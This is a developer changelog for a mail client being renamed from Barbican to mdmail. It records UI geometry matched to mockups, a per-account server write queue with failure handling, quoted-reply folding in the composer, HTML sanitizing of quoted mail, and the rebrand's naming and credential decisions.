- v23-c1 was already an ancestor of v24-base, so its grey segment, 34 px nav rows, muted labels, 28 px title and the Backup row came with the base; nothing to merge. The palette-copy card workaround and `draw_cards` (four-line frames) are gone: `Form::inline(820)` draws rounded group cards, headings above them, per-group descriptions (`describe_group` from each section's desc), and the dropdown menu keeps the menu colour (checked: `settings-appearance-menu`).
- `Style::on_pill` is on (selected segment in the grey `on`). Appearance: the theme choice is `show_as_theme_cards` (Light, Dark, System split), Mail layout is `show_as_layouts`. Done in `Page::decorate`.
- Probes: settings-shell and settings-appearance coordinates moved for the 820 column (app segment rect via `on_mock`); new probe files for both themes of shell, appearance, notifications, accounts, security, and an open-dropdown state.
- Open: no accent swatches, slider rows or child rows yet (the schema has no accent/radius/shadow rows; the mockup's Warm/Cool themes do not exist); Reading-pane-at-bottom preview reuses the focused-list columns; the notifications page has no volume or quiet-hours rows (not in the schema).
- Tightening pass (measured from the -mock/-app PNG pairs): title and subtitle, heading, card left/top/right edge, toggle x, nav row (x, y, width, label x, icon) now within 1 px of the mock; probes `S.*` in settings-notifications-dark/light keep them there. A "Theme" heading is inserted over the theme cards (Page::load). Left: row heights are the toolkit's (a row with help is 52 px, the mock's 54; a plain row 46, the mock's 39), the search field is the toolkit's (drawn 28 high now, its border is lighter: 108 vs the mock's 66), the nav/page divider is the window frame's (283 vs 284).
- Measured pass 2 (appearance, shell, accounts, security, both themes): theme card (154x120, 2 px accent / 1 px line border, 12 gap), layout preview (58 px box), dropdown (28 high, dark colours) and card/title geometry match the mock; the theme pictures use the mock's side-column shade (243 / 38). Toolkit asks, for the coordinator: (1) help rows 52 vs 54 (55 with a dropdown); (2) plain rows 46 vs 39: no-help rows use 9 px pad, the mock 5.5; (3) search field border 108 vs 66 (dark); (4) group heading text 1-2 px right of the mock; (5) segmented track: dark fill 51 / border 63 vs mock 44 / 66, light fill 243 / border 230 vs mock 252 / 213 (opt-in Style::segment_track: Option<(Rgb fill, Rgb border)>); (6) dropdown, light: fill 255 / border 220 vs mock 252 / 213 (dark matches); (7) dropdown width 134-154 (sized to the longest option, min 130) vs the mock's 200: opt-in Form::dropdown_width(id, w) or Style::dropdown_min_w; (8) segmented only when <= 4 options and total <= 330 px, so the mock's 4-option Density (362 px) is a dropdown: opt-in Form::show_as_segments(id); (9) layout preview label area 33 vs 34 px. For lane v24-b: the settings nav/page divider is at x=283, the mock's at 284 (the window frame's side pane).

## v24-b shell against its mockups (2026-12-01)

Measured on the mockshot pairs (`../v24-b-shots/`), light for the sidebar, dark for the rest.

- Frame: the panes are 1 px apart as in the mockups (`layout::SPLIT`): the sidebar's rect is 233
  (232 + the split line at x 284), the list's 381, the strip 53; the content starts 1 px under the
  title row (`CONTENT_TOP`, the kit's `.content` border) with a 1 px line and an 8 px top-left
  corner (`draw_content_edge`). Everything in the list, reader, settings and files views moves
  down 1 px and the reader 2 px right against v24-base: the mockups have them there (pane head
  title 54 in the mock, 53 before). Lanes A and S: re-measure after merging.
- Rail: buttons start at title + 2 (were + 6), the selected mark is inside the button (x 6, inset
  12), icons muted (selected: text), badge 18 high / 11 px / top 2 right 1.
- Sidebar: rows at x 56 (were 60), icon centre +18 (system) / +40 (under a section), text +36 / +58,
  counts 10 from the row's end, first row at 138 (rows sit at the top of their 30 px pitch),
  names regular, Compose at x 58 and 109 wide, meter 66..266 with the mock's track colour.
- Folded strip: 40 x 36 buttons at x 55, Compose 46..82, rows from 90, 13 px group breaks
  (system / folders / tags) with a line, quiet count pills, unfold 30 px square at the foot.
- Toasts: the status line is drawn by the toolkit's `toast_stack` (`window/toasts.rs`): glyph,
  Undo link and countdown for a sent message held for undo (the only undo Barbican has), close on
  errors, up to three piled, 6 s (errors 12 s). `status` stays the model (Escape clears it, the
  automation reads it). New automation command `toast TEXT`.
- Empty state (`ui/empty.rs`): 64 px tile, 18 px heading, one sentence, in the list pane. The
  action ("Go to Archive") is not built; its room is kept.

Not built / not reachable (needs a feature, not shell geometry): notification centre and the rail
bell's unread dot (no notification model), permanent-delete confirm dialog (the only modal is the
risky-attachment one in `reading.rs`), error pane and loading skeletons (list/reader panes), the
rich account switcher (a toolkit menu stands in: 353 wide, no avatars), sign-in details (Server
field vs the mock's resolved line, SSO icon, access-token link, card 9 px higher in the app), the
reader's empty state (reader_pane.rs). Left on purpose: the search field's resting edge is the
toolkit's 3:1 one (a11y), the mock's Mica gradient is flat `title`.

Not verified: dark sidebar shots, the Undo toast with a real send (no demo path), reduced motion.

### v24-b round 2 (2026-12-01)

- Dark: sidebar (expanded, folded), empty state and toasts shot dark (`*-dark.toml`); geometry matches (all pass). Left as is: the mock's faint sidebar tint over `--page` (Mica gradient), the avatar hue (hash of the name, mock blue), the empty state's "Go to Archive" button (not built).
- Hover/press matched to kit.css: rail hover only (no press), Compose accent-hover 10% / press 20% of `--popup`, section heads `.exp-head:hover`, fold chevron to text colour on hover.
- Reduce motion: the "reduceMotion" setting sets the toolkit animator's policy each frame (on: Never, off: Always, system: System); toasts, chevrons and the spinner then move nothing.
- Sign-in: card 530 high (+46 with the Server field, +62 with the code); mock spacing and 28 px fields; after discovery the Server field becomes the mock's "Server: HOST, found from your email domain" line (the host edits it back into the field); the SSO button.
- Not built: the access-token link (no token sign-in); the account popup as a custom 330 popup (the toolkit at 201a373 has no heading or two-line rows; today's menu is 330 wide).
- Account popup (corrected): built on the toolkit menu rows (heading, two-line with a Tile lead, detail = address, unread as the hint), 330 wide, opened from the rail avatar at x=60, 14 over the foot. Toolkit asks: a 2 px gap between two-line rows (mock pitch 54, toolkit 52), a lit fill with the accent mark for the current row, a quiet pill for the unread count, a chip for "Sign in again". The 4th mock account is demo data (lane A). reduceMotion labels are System / On / Off; Off animates even when Windows asks for less, as motion::reduce_for always did (the setting wins over the system).

## v24-f Files screens against their mockups (2026-12-01)

Measured on the mockshot pairs (`../v24-f-shots/`), light and dark. Probes: files-list 13/13 (light and dark), files-grid 7/7 (light and dark); before, files-list was 0/2.

- Layout (`ui/files_page.rs`, `Page::draw`): the page now draws the Files sidebar too (Upload, My files / Recent / Starred / Shared with me / Trash, the Folders tree, the storage meter; `side_parts` like the mail one), the 52 px head (breadcrumb, New, Upload, line, Sort, grid / list switch, Details), the toolkit `Table` header (30 px, check column 44) over 28 px rows on a 30 pitch with the toolkit check boxes, and the 300 px Details panel (preview 150, name, Open / Download / More, facts, "Shared with N people"). Grid: 148 px tiles, 168 high, 10 gap. The picker keeps its own drawing (`draw_pick`).
- Matches the mocks to 1 px: head buttons, column and row positions, row and tile fills, sidebar rows and Upload width (106), preview box, Details x (980). Rows' non-name columns sit 4 px left of the header's, as in the mock (its rows are inset 4).
- New: Recent / Starred / Shared with me as lists (`files::virtual_keys`, locations `@recent` ...), sort by head click or the Sort menu, a More menu and a right click menu on rows (`Act::Menu`, `Pick::File`), Star, `files view grid|list`, `files details on|off` automation. Demo drive restructured to the mock's (Projects > Offsite ...; 2.1 of 10 GB).
- Not built: upload conflict dialog (the app has no conflict prompt: a taken name gets a number; owner has not decided), file preview / lightbox (files-preview), thumbnails for pictures (tiles show the type icon), the people avatars in the Shared column and the people rows in Details (needs Principal names; the column shows a people icon), a Share button (public links wait for plugins), multi-select (check boxes mirror the single selection; the actions are single-item), a New menu (New = new folder).
- Left over: the title search says "Search mail" in Files; the Folders order is alphabetical (mock: Projects first); sizes use the app's binary units ("2 GB of 9.3 GB").
- Toolkit asks: table header (a) hairline between columns full height as the mock's `border-right`, now inset 7; (b) sort mark: the mock draws `ic-up` 12 px, the toolkit draws its SORT glyph; opt-in `SortMark::Chevron`. `table::draw_row_fill` squares: the mock's rows have radius 5 (pane::draw_row_fill used instead); opt-in `Selection::Rounded(5)`. propgrid: mock `.kv` has a fixed 96 px label column, 12 gap and 24 pitch, toolkit takes the widest label, gap 16: opt-in `PropGrid::with_columns(label_w, gap)`; the kv is drawn by hand. Subtle buttons: icon ink is muted in the mock, the label's in the toolkit.

## v24-a mail and densities (2026-12-01)

* `BARBICAN_DEMO=mockups` (automation, throwaway profile only; `1` is unchanged): `ui/demo_mock.rs`
  has the 12 inbox rows of the mail mockups (senders, subjects, previews, times, tags, unread, stars,
  clips, thread counts), the folder tree and counts (Inbox 12, Drafts 2, Spam 3, Projects 4,
  Offsite 1), the tags (Work, Urgent, Receipts, Travel, News, Family) and Ada Fernwood's open
  message (quote, 3 attachment cards, picture built in, no banner). Account 0 only. mockshot runs
  `mail-*` mocks on it (a probe file may say `demo = "1"`: mail-thread does).
* Densities: probe files `mail-densities-{xc,regular,comfortable}` beside `mail-densities`
  (compact). One-line rows: the sender column is 160 px always (the subjects line up; the old code
  shrank it per row), marks 25 px apart and 12 from the time (kit `.mrow.dense` gap 12).
* List date label "Yesterday" / weekday (mock) instead of "Mon 18:20" in the default format.
* List pane 381 wide (splitter 665 with the sidebar's own 1 px), date heading 3 px up, reader
  subject 2 px down. `tools/mockshot/measure.py OUT SCREEN NAME x0 y0 x1 y1 [@ ay0 ay1]..` prints ink
  runs of a band in the mock and the app.
* A5.icon-tile: the app lacked the element (it drew two lines of text). The reader now draws the
  mockup's summary: stacked cards, "N emails selected", "From ...", Archive / Delete / Mark as read /
  Move to / Tag buttons (they do what the selection bar does) and the key hints.
* Probes fixed: A2.subject-size (the mock's own subject, 393), A1 on the mockup message, the tag
  probe opens the menu with `tool tag`.
* Left: the mock's rows are 76 or 78 high (a chip row is taller), the toolkit list has one row
  height; panes have a 1 px top border in the mock (y 40) the app lacks; the list/sidebar edge is
  1 px left (sidebar, v24-b); reader: no tag chip after the subject, no quote bar, star tile, "Save to
  Files", the cards' more button; the paragraph gaps (plain text vs HTML in the mock). mail-tag: the
  menu opens (`shell` says so) but the capture does not show it, so B5.flyout-w cannot pass.
  mail-thread A4.card-h (40 vs 48) was already failing.

### v24-a lane D (2026-12-01)

Done: reader tag chip, star tile, quote bar, attachment more button, banners in the body column (toolkit inline actions, invitation last), card fill, 1 px content top border, toolbar groups and widths from the kit, Move picker as a flyout under the Move button (300 wide), tag menu 260 wide. Probes: mail-3pane 18, -light 6, -a1 5, multiselect 2, densities 1 each, attachments 1, banners 2, tag 1, move 2.

Left, with reasons:
- Row height 76 (no chip row) vs 78 (chip row): the toolkit list has one fixed row height. Toolkit ask: in `list::rows` / `sections` an opt-in per-row height callback (`row_h(i) -> f32`, default the fixed height) so a row with a chip line can be 2 px taller; today every row is 78 or every row 76.
- Tag and Move flyouts: toolkit at 201a373 has no menu `heading`, `two_line`, `lead` colour dot, `multi_check` or `keeps_open`; the tag flyout's header, filter field and "Manage tags" need them. The Move picker has no filter field or "New folder" yet (no action behind them).
- Not started (no probe files, not built): mail-context-menu, mail-search-filters, mail-search-suggestions, mail-command-palette (Barbican has no command palette), mail-shortcuts (no `?` sheet), mail-focus (the focus layout exists: mailLayout=focus; needs a probe and pass).
- mail-thread: A4.card-h 40 vs 48 still fails (1/2).
- Save to Files: backend `reader::save_to_files` exists, no UI flow.
- Sidebar 1 px narrow and rail gaps: v24-b.

### v24-a lane D part 2 (2026-12-01)

Done: mail-thread (cards 50 px with 8 gap, "N more messages" between hairlines, the open message a card with reply and more, quick reply bar, count after the chip; the mockups demo has the six-message "Server move checklist" on row 8 via `demo_mock::thread_extra`); tag flyout from toolkit rows (`new_marked`, `multi_check` keeping the menu open through `Menu::activate` / `menu_keep`, colour dots painted over a ring icon by `paint_tag_dots`, Create / Manage tags open Settings > organize); empty / loading / error panes (`ui/states.rs`; list skeleton, reader skeleton, empty tile + keycaps, "Go to Archive", the offline bar and error pane); automation `state off|empty|loading|error` (automation only) and `ctx at X Y`; context menu in the mock's order with Delete in the error ink and "Find emails from"; probe files mail-context-menu, -focus, -search-filters, -search-suggestions, light variants of banners, attachments, tag, move, shell-error and -loading.

Left, with reasons:
- Tag flyout: no filter field (the toolkit menu has no field row; ask: a `Menu` header slot for a text field), ticks are check marks not tick boxes, the dot and label columns are the toolkit's fixed 18 / 20 / 18 (mock 21 / 40 / 52).
- Move picker is the app's own panel (not a toolkit menu): no filter field, "New folder", chevrons or accent bar yet.
- Context menu: no Pin, Rules or the Move / Tag cascades with "Recent" (Move to and Tag open their dialog / flyout); hints show the real keys (Shift+R) where the mock shows letters.
- mail-search-suggestions: the dropdown (chip row, People, Recent, Advanced search) is not drawn at all (`search_ui::suggestions` has the data); B9.popup-w fails until it is. mail-search-filters: no Filters button, chip row or Filters panel (Bulwark advanced search); the results head says "Results for ..." with tabs.
- mail-command-palette and mail-shortcuts: Barbican has neither; not built.
- Thread: collapsed dates read "25 Nov 03:03" (mock "Thu"), avatar tile colours are hashed (mock teal), the open card has no "Show quoted text" fold, toolbar shows labels (mock thread is icon only). The list is 1 px wide of the mock in the focus layout (rows 2 px narrower), row height 76 / 78 (toolkit).
- The error pane is a picture (Try again / Retry now do nothing); the app has no real "not connected" pane yet.
- Sidebar 1 px narrow: v24-b.

### v24-a lane D part 3 (2026-12-01)

Done: the error pane's "Try again" and the offline bar's "Retry now" are real (`Shell::retry_now`: the forced picture goes, folders, list and storage are asked for again; the demo says "Reloaded."). The search dropdown (`window/searching.rs`): operator chips, People, Recent searches (cross removes), Advanced search; Up/Down/Enter/Escape, a click picks; Ctrl+Shift+F opens Advanced search. Filters (results head: "Results", "N found in All folders", Filters button, removable chips, Clear all; the Filters panel writes only existing `gsearch` terms: `from:`, words, `after:` (Date steps Any time / Past week / month / year), `is:unread|read|starred`, `has:attachment`, keeps `to:`/`subject:`/`before:`/`in:`). `demo::search` honours the operators. Move picker: filter field, chevrons, accent bar, 28 px buttons. Thread: collapsed dates (time / Yesterday / weekday / day month), icon-only toolbar in a conversation.
Left, with reasons:
- Dropdown: the mock's "to" and "in:Archive" chips/rows are not built (`in:` takes trash/junk only; no "search mail to" in `search_history`); no row is lit at rest (the mock lights the first; Enter would hijack the typed search).
- Filters panel: no "Search in" and no "Size" (gsearch has neither term; no new semantics), Date is a stepping control not a dropdown (the app has no `Dropdown` use yet; toolkit ask: none, wire `dropdown::Dropdown` + `draw_dropdown_menu`), From is a text field not a contact token; results head dropped the tabs and Refresh/More as the mock does (Read in the panel replaces the Unread tab). The chip row does not wrap.
- Move picker: no "New folder" (folder creation is its own job); no match highlight in names.
- Thread: no "Show quoted text" fold (the reader styles the quote, it has no fold); avatar colours still hashed.
- Tag flyout / context menu / toolkit asks of part 2 unchanged.

Review fixes (lane D part 3): the Move picker's keys, scroll and Enter use only the rows the filter shows (`Picker::step`, `chosen`); the mail view's click areas (Go to Archive, error pane buttons) are cleared each frame and gated on the mail view; dropdown hover only lights a row (Enter is the typed text unless an arrow key chose one); the Filters panel rewrites only the terms it owns (`compose`, tested), chips do not add an existing term; the selection summary follows the live selection and offers Mark as read / unread like the bar; tag flyout keys 1-9 toggle, reader tag chips refresh, server writes go through one ordered queue (`remote_queue`); the quick reply bar uses the account's name and names its recipients (it is Reply all); the results head has a More menu (Refresh, Select all, Mark all as read); collapsed thread dates use the list's label, so the date format and 12 hour settings apply (the setting exists: default = mockup style, relative, full), the list is unchanged.

## v24-brand default theme in the owner's crimson (2026-12-01)

- The default palette lives in `src/ui/metrics.rs` (`Colours::new` -> `branded(dark)`): the toolkit's `theme::DARK` / `LIGHT` run through `tokens::accented` with the brand accent, which derives the selected-row tint (`on`), the text selection and the text on the accent, as it does for a chosen accent. The settings page's theme cards use the same. There is no accent setting in Barbican yet (the toolkit's `AccentFrom` is not used), so nothing of a user's choice is touched; high contrast is not built in the app (`cx.high_contrast()` only), the toolkit's system palette stays as Windows defines it.
- Brand #db2d54 under white text is 4.65:1 (fine for filled buttons), but as ink on the light pane 4.2:1 and on the dark bar 3.1:1. So: light accent #d5254c (white 5.0, page #fbfbfb 4.9, pane #f3f3f3 4.5), dark accent #e66b86 (page #202020 5.3, bar 4.9, popup 4.5; text on it black 6.4). `on` light #eed2d8, dark #5c3941; selection light #df5b78, dark #8d4958. The test `the_default_accent_is_the_brand_crimson_and_reads` holds the ratios.
- `docs/mockups/tokens.css` carries the same values; `tokens-skin-cool/warm.css` (light accent was LIGHT's) take the crimson with `on` and selection computed as `accented()` does. The other skins have their own accents and stay. The theme-card previews and the first accent swatch in `settings-appearance.html` follow.
- Not changeable here: the toolkit's info infobar fill (#eef5fc / #1b2a33, pinned rev) stays blue-tinted under the now crimson info ink (4.3:1 light, 4.1:1 dark on that fill); the mockups keep the same blue fill. Avatar tiles, file-type and tag colours are not the accent and stay.
- The app icon, tray icon and installer icon (`ui/barbican.svg`, `packaging/icons`) were already the crimson #db2d54 rounded square with the white mark; the title bar and sign-in draw the mail glyph in the accent per the mockups, unchanged.
## v24-queue server writes, one lane per account (2026-12-01)

- `src/writeq.rs` replaces `remote_queue` (one global thread). Every mail write (move, delete, archive, spam, star, read, tag) goes through `writeq::mail`, from the reader, the list, the menus (`Shell::applied`) and the notification buttons (`toast_mail`, which had its own thread). One lane (thread) per account, keyed `base|accountId`, made on the first write; writes of one account keep their order, different accounts run side by side. Keying by message was not done: overlapping selections would need set intersection, and per account is already ordered for every message.
- Fail fast (as changed in round 2 below): a write that could not connect fails every write already waiting in that lane at once, each through its own `done` (its own count rollback, reload and message, as before). Later writes try the server again. No automatic retry (there was none).
- Sign-out (`app::sign_out`) forgets the account's lane: a running write finishes, waiting ones are not sent (the account's data is wiped anyway).
- Quit: after the window closes (`ui::run`), `drain(3 s)`: no new write is taken, the lanes get up to 3 s, then waiting writes are not sent. Chosen: roll back, not keep. The app keeps no offline action store (the list is in memory; the next start reads the server), so a write that did not go shows as not done next start; a desktop notification ("N mail changes had not reached the server when Barbican quit...") is shown so it is not silent. It is shown regardless of the new-mail notification settings.
- Panics in a write or its `done` are caught; nothing runs on the UI thread; undo-send and the delete questions are untouched.
- Tests (`writeq::tests`): order per account, two accounts in parallel, fail-fast on a connection error (others not run, each hears the error, a later write runs), a server refusal does not fail the rest, panic caught, quit drain (in time; bounded with a slow lane; nothing taken after), sign-out drops waiting writes, a notification action queues behind a reader action on the same lane (fake client).
- Live (local Stalwart, alice, a temporary ignored test, removed): 7 quick tag/read/star toggles on one message reached the server in order in 20 ms, the last toggle won; alice restored. A port that accepts and never answers: 5 queued writes all failed at 30.0 s (before: 150 s). A closed port: the real error is "error sending request for url (...)", matched. Not checked live: delete, the GUI path itself, the quit notification.
### v24-queue round 2 (review FIX FIRST)

- Rows go back locally: `mail::revert_for` (before the local change) and `mail::settle` (when the write answers, UI thread, in lane order). Marks and tags keep, per (row, keyword), the value the server last had and how many writes are on their way; a failed write sets the row back to that value once no later write on the keyword waits (the review's Trash case: unread, Red, unread all failed -> read, no label). A failed move or delete puts the rows back at their index (same list generation only; their keywords are as they were when moved). `forget_list` clears it.
- Stale reload: a failed write marks the list stale (`writeq::Stale` on the Shell) instead of reloading per write; the list and folders are read once on the next answered request (a write that goes through, a push, a folder load), or at once when the server answered with a refusal. The flag clears only when that reload lands.
- Error kinds: `redirect::send` says "Could not connect to the server (...)." for reqwest connect errors (refused, DNS, TLS, the new 10 s connect timeout on the 30 s JMAP client). Only that fails the lane's waiting writes at once. A read timeout ("The request timed out.") tries the next write; a second unanswered write in a row fails the rest.
- Mark read on opening (`writeq::seen`) and Mark all as read (`writeq::other`) go through the lane.
- Timings, live (temporary test against a hanging listener and a closed port, removed): hanging server, 5 writes: first at 30.0 s, rest at 60.0 s; closed port: all 5 at 2.0 s (Windows' refused-connection retry). The request gate (maxConcurrentRequests, default 4) is taken before the timer: with other requests already holding every permit on a hanging server, a write can wait up to their 30 s before its own starts, so the worst case is about 30 s more.
- Not verified: the GUI path (the Shell wiring of `writes_ok` / `write_failed`), a connect timeout to a host that drops packets.

### v24-queue round 3 (recheck FIX FIRST)

- Folder counts: `adjust_counts` keeps the unclamped sums on the folder (`_rawTotal`, `_rawUnread`) and clamps only what is shown, so deltas undone out of order add back up (Trash 2 unread: read -2, unread +3, undone -> 2, was 0). A raw value that no longer matches the shown count (the server's replaced it) is ignored.
- The stale reload reads the folders in full (`reload_folders_from(true)`, Mailbox/get, no Mailbox/changes base): failed writes never changed the server, so a delta could not correct the counts. A failed full read keeps the list stale; `Stale` also stays stale when a write fails while its reload runs.
- A row moved or deleted while its mark or tag was on its way: when the mark fails with the row out of the list, the server's value is kept (`ABSENT`) and applied when the failed move puts the row back.
- Tests: `counts_undone_out_of_order_come_back`, `a_full_folder_read_replaces_drifted_counts`, `a_failed_move_after_a_failed_tag_brings_the_row_back_untagged`, the `Stale` test extended. Not verified: the GUI path.

## v24-quote folded quoted history in the composer (2026-12-01)

What Bulwark does (`components/email/reply-quote-collapse.ts`, `quoted-html.ts`, composer `markReplyQuoteHeader`): in a reply the attribution line and the quoted original are one group, hidden behind a round "•••" pill (ink at 10%, 20% on hover, tooltip "Show quoted text" / "Hide quoted text", `aria-expanded`); the pill opens the group in place, editable, and closes it again; a caret that moves into the hidden text opens it; a click below the folded quote goes to the end of the user's own text; the folded part is still sent. A forward is not folded there. The reader folds quotes too (`lib/quote-collapse.ts`). There is no top/bottom posting setting in Bulwark (only the signature above/below the quote), so Barbican has none either.

Taken: the pill (24 x 12, rounded, `--text` at 10% / 20% on hover, three dots), fold = attribution + original together, edit in place, folded or open sent the same, forward not folded (it is open: header block and original in the text, original HTML kept while unedited). Gmail's tooltip text ("Show trimmed content") was asked for, so that is the tip, "Hide trimmed content" when open.

What existed: `Kind::Quoted { open }` was only a flag of the old `rte` layout, which the composer no longer draws; the composer is a plain `TextArea` and every message went out as text only (`Fields.plain` was always true). The reply's quote was in the text area as `> ` lines; the first keystroke rebuilt the document from the text (`Doc::from_text`), so the original HTML was never sent and nothing was folded.

Added:
- `rte/quote.rs` (`QuoteView`): `lift` takes the quote out of the starting document (the text area gets the user's text only, folded; the lead = "On ..., X wrote:" / the forward header block; text after the quote, a signature below it, stays in the text); `track` follows each edit by diffing the text (where the quote goes back in / ends); `fold` / `unfold` move the section out of / into the text; `doc` builds the document that goes out: the user's text, the lead paragraphs, one `Kind::Quoted`, the text after. Unedited quote lines (compared with the original text, whatever happened to the attribution) keep the original HTML; edited ones get HTML derived from the lines (`quote_html`: a line still starting with `>` is one more nested blockquote); a reply whose quote lines were all deleted is plain text from then on (no quote, its images dropped); an edited forward is plain paragraphs.
- Composer: `quote` field, "•••" pill part `Part::Quote` (after the body in the Tab order, Enter/Space, hover, tooltip via `Bubble::tip`, focus ring), a 24 px strip under the body only while a reply's quote exists, `toggle_quote`, `reload_body` after a signature goes in, `form().plain` false while a quote is held.
- Send format: collapsed, open and unedited: multipart/alternative; text = user text, attribution, then every original line as `> line` (the original's own quoted lines `> > `); HTML = user text as paragraphs, attribution paragraph, `<blockquote type="cite">` with the original's own HTML (its nested blockquotes, cid images). Edited quote: text the same from the edited lines, HTML from the edited lines (nesting kept). Deleted quote: text only. `outgoing` sends the quote's inline (cid) images only while the quote is in the document. Whole message as before for undo send (`Sent.doc` keeps the document, not the text area's text, so the folded quote comes back after Undo), schedule send and the send warnings (they read `compose::outgoing`).
- Drafts: an HTML draft made from a reply opens in the composer (`compose::composer_draft`: plain, or holding the composer's own quote blockquote); the quote's open/folded state is a comment `<!--bb-open-->` before the blockquote (absent = folded, also for older drafts); `check_send` strips it from the HTML that is sent.
- Automation: `composer quote` (the pill), `composer outgoing` (text, HTML, inline count), `composer state` has `quote: {open, pill}`.

Not done / left:
- The pill sits in its own strip under the text area, not directly under the last line (the toolkit `TextArea` has no content height to place it with). Opening it does not move the caret into the quote and a caret moved into a folded quote cannot happen (it is not in the text).
- Top/bottom posting: no setting exists in Barbican or Bulwark; the reply is always on top.
- Editing the quote in any line drops its HTML images (the HTML is derived from the lines); an untouched quote keeps them.
- The reader: Bulwark folds quoted history of received HTML mail behind "•••" (`lib/quote-collapse.ts`); Barbican's reader only styles a plain text quote (bar, small muted text). Not changed (reader code is v24-a's; the mockups show no fold). 
- Superseded below: folding is now one undo step and Ctrl+Z follows it.
- Checked against the local Stalwart, see the interop section below.

### v24-quote interop and review fixes (2026-12-01)

- Markup of our reply quote: Gmail's (`div.gmail_quote.gmail_quote_container > div.gmail_attr + blockquote.gmail_quote[type=cite]` with Gmail's inline style), so Gmail, Thunderbird and Apple Mail fold it; the original's own markup stays inside, one level deeper. Text part: "On ... wrote:" + one "> " per level (RFC 3676).
- Headers: References = parent's References (or its In-Reply-To) + its Message-ID, each once, root + newest 11 kept (12 at most); one `Re:`/`Fwd:` (RE:, AW:, SV:, Re[2]: folded); a plain-text original is quoted as text, an HTML-only one gets a nested text part.
- `rte/sanitize.rs`: allowlist sanitizer for quoted originals and reopened drafts (replaces the strip-list `clean_quoted_html`): quote marker classes/ids, dir, type=cite, filtered style, href http/https/mailto, src cid:/data:image only; remote images become their alt text; scripts, handlers, forms, frames, link, base, svg, comments go.
- "Plain text only" (`plainTextMode`) sends replies and forwards as text with the "> " quote and no cid images. Forward drafts reopen in the composer (the forwarded original is marked `<!--bb-fwd-->`..`<!--/bb-fwd-->`, stripped when sent).
- Quote tracking: the start snaps to a line end; an edit from above into the quote makes the changed lines the user's. The quote's text is cleaned like the text area's (no false "edited" on open). Text below a folded quote is shown below the pill (a blank line between holds it). Toggling replaces only the changed range (one undo step); undo/redo of a fold brings the quote's state back.
- Tests: `src/ui/composer_interop_tests.rs` (ten generated fixtures in `src/fixtures/mail/`: Gmail, Gmail 3-level, Outlook, Apple Mail, Thunderbird, Yahoo, Proton, Fastmail, Gmail plain text, HTML only; 6-round Gmail chain, mixed-client chains, also through save and reopen).
- Live check (local Stalwart, alice to bob, @barbican.test only): each fixture imported into alice's Inbox, Barbican's reply built with `build_email_object`, submitted, bob's raw MIME checked (multipart/alternative text then HTML, UTF-8, lines under 998, In-Reply-To/References, one Re:, quote markers kept, no marks leaked, no unsafe markup); everything removed afterwards. Not checkable here: how Gmail's own web UI and Outlook render and trim it.
- Second recheck: style values are entity-decoded to a fixpoint, allowlisted by property and written decoded; hrefs and srcs are checked decoded; classes and ids are limited to quote markers; all comments are stripped from originals. The draft marks carry a per-installation secret (`draft-mark.txt` in the config folder), so a received mail cannot plant them (drafts moved to another installation reopen without the open/forward state). `quote_html`, `html_text_nested` and the blockquote matching in `import_with_quotes` are linear with a depth cap of 100.
- Known gap: select-all, delete, then Ctrl+Z in the body returns the quote's lines as plain "> " text; the quote then goes out as text only, without its HTML part (the quote state is not restored by that undo).

### v24-quote2 (2026-12-01)
- Visual spoofing: the style sanitizer rejects negative lengths, `display:none`, `!important`, transparent and near-transparent colours, font sizes under 6px (0.4em, 40%), line-height under half a line, text-indent, text-shadow, unicode-bidi, the font shorthand, height/max-height and length vertical-align; `visibility` and `opacity` are not on the allowlist. `<font color=transparent>` goes too. Not detectable: text coloured like the page background.
- The draft-mark token file is made through a temporary file hard-linked into place (racing instances end with one token), user-only mode on Unix (on Windows it inherits the profile folder's ACL); an invalid or unreadable file is logged (no token) and left alone, with a session token in memory; a failed write keeps the token in memory.
- A draft sent from another client carries the `<!--bb-...:TOKEN-->` comments (invisible); Barbican strips them from every message it shows (`prepare_message_body`), and the sanitizer strips them from any quoted original. Other clients keep them, as comments. They hold this installation's secret, so such a mail lets its recipient forge marks only for drafts of that installation, which only matter once they sit in a draft Barbican opens: left as is.
- Select-all, delete, Ctrl+Z: not fixed (the undo returns the quote as plain "> " lines; sent as text only). The fix needs the text area's undo to tell the composer which step it undid.
- Recheck: font sizes are plain numbers only (no exponent, no vw/vh/ex/ch/Q/cm), px 6+, pt 4.5+, rem 0.8+, em and % never under 100% (they compound when nested), no `smaller`, no `font-size-adjust`; colours carry no alpha (3/6 digit hex, three-argument rgb/hsl, no `/`); a safe `font:` shorthand becomes size/weight/style/line-height/family. The token file: an empty file is re-read for about 100 ms, an empty or invalid one is replaced (tmp + link, or rename where there are no hard links), an unreadable one is left alone. Residual, as in Gmail: white-on-white text, width:0, big margins.
- Sizes: font-size is px 6-48, pt 4.5-36, rem 0.8-3 or an absolute keyword (never em, %, larger, smaller); line-height is `normal` or a unitless 1-3; vertical-align is a keyword; `<font size>` is 1-7. A huge or tight line can no longer paint over its neighbours.
- Boxes: padding, margin and border components are capped at 10px (8pt, 0.7em, 1.5ex, 10%); our quote blockquote carries `overflow:hidden` so a quoted original cannot paint outside it (clients that honour it); `<big>` is dropped (text kept). Barbican's own reader renders messages through `mailview`, not changed here.
- Boxes by element: no % in padding, margin or border; inline elements (and anything with display:inline) take px/pt only, no vertical padding or margin, borders up to 3px; block elements up to 1em/1ex/rem or 10px. Our quote blockquote carries `overflow-x:auto` (not hidden: wide content scrolls).

## v25-rebrand: Barbican becomes mdmail (2026-12-01)
- Name: every user-visible "Barbican" is "mdmail" (lowercase, as the family writes it); crate and bin `mdmail` (mdmail.exe); env vars `MDMAIL_*` with no fallback to `BARBICAN_*` (owner: no other users). Repo is Kaan88/mdmail.
- Kept on purpose: the Inno AppId {ACE04D99-4564-4E70-9A43-FE47A6A0E3B5} and the MSI UpgradeCode (Hub's uninstall key, upgrade over Barbican); the settings-sync metadata namespace `org.barbican.settings` and the calendar-feed uid prefix `barbican-feed-` (both name data already on the server); the 0.1.0 legacy keyring service `Barbican` (only read to adopt pre-0.2 entries); mbox import still trusts `From barbican-export` and settings import still takes `"app": "barbican"` files.
- No data migration in the app (owner's decision): config is %APPDATA%\mdmail (Linux ~/.config/mdmail), data %LOCALAPPDATA%\mdmail (~/.local/share/mdmail), secrets `mdmail/<profile>/<name>` (Windows generic credential; Linux Secret Service service `mdmail`, user = that target). The owner moves Barbican's dirs and credentials by hand.
